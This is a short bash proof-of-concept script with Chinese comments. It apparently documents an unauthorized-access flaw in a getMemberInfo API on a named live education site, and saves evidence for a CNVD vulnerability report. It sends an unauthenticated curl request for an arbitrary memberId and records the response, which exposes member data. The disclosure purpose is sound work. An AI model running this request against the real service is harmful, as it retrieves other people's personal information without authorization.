#!/bin/bash
# 复现 getMemberInfo 未授权访问（无 token 请求），生成完整证据
# 用法: ./fetch_noauth.sh <memberId>
MID="${1:?用法: ./fetch_noauth.sh <memberId>}"
OUT="evidence/cnvd/getMemberInfo_noauth_${MID:0:8}.verbose.txt"
{
  echo "===== 请求时间: $(date -u '+%Y-%m-%dT%H:%M:%SZ') ====="
  echo "===== 请求（无 Authorization 头）====="
  curl -v "https://mooc.ctt.cn/api/v1/human/member/getMemberInfo?memberId=$MID" -H "Accept: application/json" 2>&1
} > "$OUT"
echo "证据已存: $OUT"
grep -E '^> |^< HTTP|^\{' "$OUT" | head -15
